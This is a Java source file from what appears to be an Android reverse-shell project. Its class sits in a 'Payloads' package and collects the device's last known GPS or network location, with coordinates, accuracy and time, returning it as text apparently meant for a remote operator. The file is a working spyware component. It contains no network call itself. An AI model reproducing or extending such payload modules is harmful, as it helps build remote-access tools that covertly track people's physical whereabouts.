package com.example.reverseshell2.Payloads;

import android.Manifest;
import android.content.Context;
import android.content.pm.PackageManager;
import android.location.Location;
import android.location.LocationManager;

import androidx.core.content.ContextCompat;

public class locationManager {

    private final Context context;

    public locationManager(Context context) {
        this.context = context;
    }

    public String getLocation() {
        StringBuilder result = new StringBuilder();
        try {
            if (ContextCompat.checkSelfPermission(context, Manifest.permission.ACCESS_FINE_LOCATION) != PackageManager.PERMISSION_GRANTED
                    && ContextCompat.checkSelfPermission(context, Manifest.permission.ACCESS_COARSE_LOCATION) != PackageManager.PERMISSION_GRANTED) {
                return "Location permission not granted\n";
            }
            LocationManager mLocationManager = (LocationManager) context.getSystemService(Context.LOCATION_SERVICE);
            if (mLocationManager == null) {
                return "Location service unavailable\n";
            }
            boolean gpsEnabled = mLocationManager.isProviderEnabled(LocationManager.GPS_PROVIDER);
            boolean networkEnabled = mLocationManager.isProviderEnabled(LocationManager.NETWORK_PROVIDER);

            Location best = null;
            if (gpsEnabled) {
                Location location = mLocationManager.getLastKnownLocation(LocationManager.GPS_PROVIDER);
                if (location != null && (best == null || location.getTime() > best.getTime())) {
                    best = location;
                    result.append("GPS Location\n");
                }
            }
            if (networkEnabled) {
                Location location = mLocationManager.getLastKnownLocation(LocationManager.NETWORK_PROVIDER);
                if (location != null && (best == null || location.getTime() > best.getTime())) {
                    best = location;
                    result.setLength(0);
                    result.append("Network Location\n");
                }
            }

            if (best != null) {
                result.append("Latitude is ").append(best.getLatitude()).append("\n");
                result.append("Longitude is ").append(best.getLongitude()).append("\n");
                result.append("Accuracy is ").append(best.getAccuracy()).append(" meters\n");
                result.append("Time: ").append(new java.util.Date(best.getTime())).append("\n");
            } else {
                result.append("Not able to get Location, GPS and Network location are disabled or have no fix\n");
            }
        } catch (SecurityException e) {
            return "Permission denied: " + e.getMessage() + "\n";
        } catch (Exception e) {
            return "Location error: " + e.getMessage() + "\n";
        }
        return result.toString();
    }
}
